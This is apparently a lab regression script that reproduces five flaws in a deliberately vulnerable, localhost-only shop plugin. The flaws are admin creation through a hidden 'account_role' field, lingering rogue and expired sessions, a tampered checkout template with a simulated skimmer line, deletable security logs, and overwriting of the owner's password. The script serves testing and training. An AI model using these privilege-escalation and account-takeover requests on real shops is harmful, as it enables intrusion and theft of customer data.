#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の問題が実際に起きることを1件ずつ確かめる。
# 期待どおりに再現できなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21620}"
BASE_URL="http://127.0.0.1:${PORT}"
TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
export BASE_URL TMP_DIR RUN_ID PORT

cat > "$TMP_DIR/labhttp.py" <<'PY'
import json, os, sys, urllib.error, urllib.parse, urllib.request

BASE = os.environ["BASE_URL"]

def req(method, path, *, json_body=None, form=None, token=None, timeout=10):
    data, headers = None, {}
    if json_body is not None:
        data, headers["Content-Type"] = json.dumps(json_body).encode(), "application/json"
    elif form is not None:
        data, headers["Content-Type"] = urllib.parse.urlencode(form).encode(), "application/x-www-form-urlencoded"
    if token is not None:
        headers["Authorization"] = f"Bearer {token}"
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.headers, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers, e.read().decode("utf-8", "replace")

def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)

def expect(status, body, want_status, label):
    if status != want_status:
        fail(f"{label}: expected HTTP {want_status}, got {status} body={body[:200]}")
    try:
        return json.loads(body) if body.lstrip().startswith(("{", "[")) else body
    except ValueError:
        fail(f"{label}: invalid JSON body {body[:200]}")
PY

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  rc=0
  echo "$resp" | python3 -c '
import json, sys
d = json.load(sys.stdin)
if d.get("service") != "jusnity-ec-plugin-lab":
    sys.exit(1)
if d.get("variant") != "vulnerable-main":
    v = d.get("variant")
    print(f"ERROR: expected variant vulnerable-main, got {v!r}", file=sys.stderr)
    sys.exit(2)
sys.exit(0 if d.get("orders_seeded") == 3 else 1)
' 2>"$TMP_DIR/ready.err" || rc=$?
  if [[ "$rc" -eq 0 ]]; then
    ready_ok=1
    break
  elif [[ "$rc" -eq 2 ]]; then
    cat "$TMP_DIR/ready.err" >&2
    exit 1
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-ec-plugin-lab (vulnerable-main) did not become ready on ${BASE_URL} (another service on the port, or startup failed)" >&2
  exit 1
fi
for svc in db app gateway; do
  if [[ -z "$(docker compose ps -q "$svc")" ]]; then
    echo "ERROR: compose service '$svc' is not running in this directory's project" >&2
    exit 1
  fi
done
python3 - <<'PY'
import json, os, subprocess, sys
cid = subprocess.run(["docker", "compose", "ps", "-q", "gateway"], capture_output=True, text=True, check=True).stdout.strip()
out = subprocess.run(["docker", "inspect", "-f", "{{json .NetworkSettings.Ports}}", cid], capture_output=True, text=True, check=True).stdout
gw = json.loads(out) or {}
bind = gw.get("8080/tcp") or []
if len(bind) != 1 or bind[0].get("HostIp") != "127.0.0.1" or bind[0].get("HostPort") != os.environ["PORT"]:
    print(f"ERROR: this project's gateway is not bound to 127.0.0.1:{os.environ['PORT']} (got {gw})", file=sys.stderr)
    sys.exit(1)
PY

pre_events="$(docker compose exec -T db psql -U postgres -d lab_shop -t -A -c 'SELECT count(*) FROM lab_security_events;')"
if ! [[ "$pre_events" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read lab_security_events count: ${pre_events}" >&2
  exit 1
fi

echo "=== [1] Code layer: plugin member-sync trusts the hidden account_role field ==="
python3 - <<'PY'
import os, sys
sys.path.insert(0, os.environ["TMP_DIR"])
from labhttp import req, expect, fail

rid = os.environ["RUN_ID"]
login, pw = f"lab_intruder_{rid}", f"Intr-{rid}-pass"
s, _, b = req("POST", "/plugin/demo-pay/member-sync",
              json_body={"login_id": login, "password": pw, "display_name": "x", "email": f"{login}@example.invalid", "account_role": "admin"})
d = expect(s, b, 200, "member-sync with account_role=admin")
if d != {"status": "synced", "login_id": login}:
    fail(f"unexpected member-sync body {d}")
s, _, b = req("POST", "/admin/login", json_body={"login_id": login, "password": pw})
d = expect(s, b, 200, "admin login as plugin-created account")
token = d.get("session_token")
if not token:
    fail("no session_token for plugin-created admin")
s, _, b = req("GET", "/admin/api/orders", token=token)
d = expect(s, b, 200, "orders with plugin-created admin")
names = [o["customer_name"] for o in d["orders"]]
if names != ["山田 太郎", "佐藤 花子", "鈴木 一郎"]:
    fail(f"unexpected orders {names}")
s, _, b = req("GET", "/checkout")
expect(s, b, 200, "GET /checkout")
if 'name="account_role" value="customer"' not in b:
    fail("checkout form does not carry the hidden account_role field")
open(os.path.join(os.environ["TMP_DIR"], "intruder_token"), "w").write(token)
print(f"REPRODUCED [1]: unauthenticated member-sync with account_role=admin created admin '{login}', which read {len(names)} orders.")
PY

echo "=== [2] Privilege layer: residual rogue admin, its live session, and an expired session still work ==="
python3 - <<'PY'
import os, sys
sys.path.insert(0, os.environ["TMP_DIR"])
from labhttp import req, expect, fail

s, _, b = req("POST", "/admin/login", json_body={"login_id": "ops_support", "password": "rogue-demo-pass"})
d = expect(s, b, 200, "rogue admin login")
if not d.get("session_token"):
    fail("rogue login returned no token")
for label, tok in (("rogue session", "demo-session-rogue-0813"), ("expired owner session", "demo-session-owner-expired")):
    s, _, b = req("GET", "/admin/api/orders", token=tok)
    d = expect(s, b, 200, label)
    if not any(o["customer_name"] == "山田 太郎" for o in d["orders"]):
        fail(f"{label}: orders missing expected fictional customer")
s, _, b = req("GET", "/admin/api/accounts", token="demo-session-rogue-0813")
d = expect(s, b, 200, "accounts with rogue session")
rogue = [a for a in d["accounts"] if a["login_id"] == "ops_support"]
if not rogue or rogue[0]["status"] != "active" or rogue[0]["created_via"] != "plugin_member_sync":
    fail(f"unexpected rogue account state {rogue}")
print("REPRODUCED [2]: rogue admin 'ops_support' can log in; its 2026-08-13 session and an expired owner session both read orders.")
PY

echo "=== [3] Configuration layer: tampered checkout file survives plugin disable and admin API can rewrite it ==="
python3 - <<'PY'
import os, sys
sys.path.insert(0, os.environ["TMP_DIR"])
from labhttp import req, expect, fail

tmp, rid = os.environ["TMP_DIR"], os.environ["RUN_ID"]
token = open(os.path.join(tmp, "intruder_token")).read().strip()
s, _, b = req("GET", "/checkout")
expect(s, b, 200, "GET /checkout")
if "collector.example.invalid" not in b or 'data-lab-tamper="checkout-skimmer-sim"' not in b:
    fail("tampered script line not found in checkout page")

s, _, b = req("POST", "/admin/api/plugins/demo_pay/disable", token=token)
expect(s, b, 200, "disable plugin")
s, _, b = req("POST", "/plugin/demo-pay/member-sync",
              json_body={"login_id": f"lab_probe_{rid}", "password": "Probe-pass-1", "display_name": "x", "email": "p@example.invalid"})
d = expect(s, b, 404, "member-sync while plugin disabled")
if d != {"detail": "plugin_disabled"}:
    fail(f"unexpected disabled body {d}")
s, _, b = req("GET", "/checkout")
expect(s, b, 200, "GET /checkout after disable")
if 'data-lab-tamper="checkout-skimmer-sim"' not in b:
    fail("tampered line unexpectedly gone after plugin disable")

marker = f"lab-reproduce-mark-{rid}"
orig_checkout = b
s, _, b = req("PUT", "/admin/api/templates/checkout", token=token,
              json_body={"content": orig_checkout + f"\n<!-- {marker} -->\n"})
expect(s, b, 200, "PUT checkout template")
s, _, b = req("GET", "/checkout")
expect(s, b, 200, "GET /checkout after PUT")
if marker not in b:
    fail("template rewrite via admin API was not served")
s, _, b = req("PUT", "/admin/api/templates/checkout", token=token,
              json_body={"content": orig_checkout})
expect(s, b, 200, "restore checkout template")
s, _, b = req("POST", "/admin/api/plugins/demo_pay/enable", token=token)
expect(s, b, 200, "re-enable plugin")
print("REPRODUCED [3]: plugin disabled but tampered checkout line still served; admin API rewrote the served checkout file.")
PY

echo "=== [4] Operations layer: no security events recorded, and the app role can erase them ==="
post_events="$(docker compose exec -T db psql -U postgres -d lab_shop -t -A -c 'SELECT count(*) FROM lab_security_events;')"
if [[ "$post_events" != "$pre_events" ]]; then
  echo "FAIL: expected no new security events on vulnerable main (pre=${pre_events}, post=${post_events})" >&2
  exit 1
fi
can_delete="$(docker compose exec -T app python3 -c '
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    conn.execute("DELETE FROM lab_security_events")
    conn.rollback()
print("DELETE_ALLOWED")
')"
if [[ "$can_delete" != "DELETE_ALLOWED" ]]; then
  echo "FAIL: expected app role to be able to delete security events on main, got: ${can_delete}" >&2
  exit 1
fi
echo "REPRODUCED [4]: admin logins, plugin role tampering and template rewrite left 0 new events; app role may DELETE events."

echo "=== [5] Code layer (cont.): member-sync overwrites the existing legitimate admin ==="
python3 - <<'PY'
import os, sys
sys.path.insert(0, os.environ["TMP_DIR"])
from labhttp import req, expect, fail

rid = os.environ["RUN_ID"]
new_pw = f"Takeover-{rid}"
s, _, b = req("POST", "/plugin/demo-pay/member-sync",
              json_body={"login_id": "lab_owner", "password": new_pw, "display_name": "x", "email": "x@example.invalid", "account_role": "admin"})
expect(s, b, 200, "member-sync overwrite of lab_owner")
s, _, b = req("POST", "/admin/login", json_body={"login_id": "lab_owner", "password": new_pw})
expect(s, b, 200, "lab_owner login with attacker password")
s, _, b = req("POST", "/admin/login", json_body={"login_id": "lab_owner", "password": "owner-demo-pass"})
expect(s, b, 401, "lab_owner login with original password")
print("REPRODUCED [5]: member-sync replaced the legitimate admin's password (original password now rejected).")
PY
docker compose exec -T db psql -q -v ON_ERROR_STOP=1 -U postgres -d lab_shop -c "UPDATE lab_accounts SET password_hash = crypt('owner-demo-pass', gen_salt('bf', 8)), display_name = '店舗管理者（デモ）', email = 'owner@example.invalid' WHERE login_id = 'lab_owner';"

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
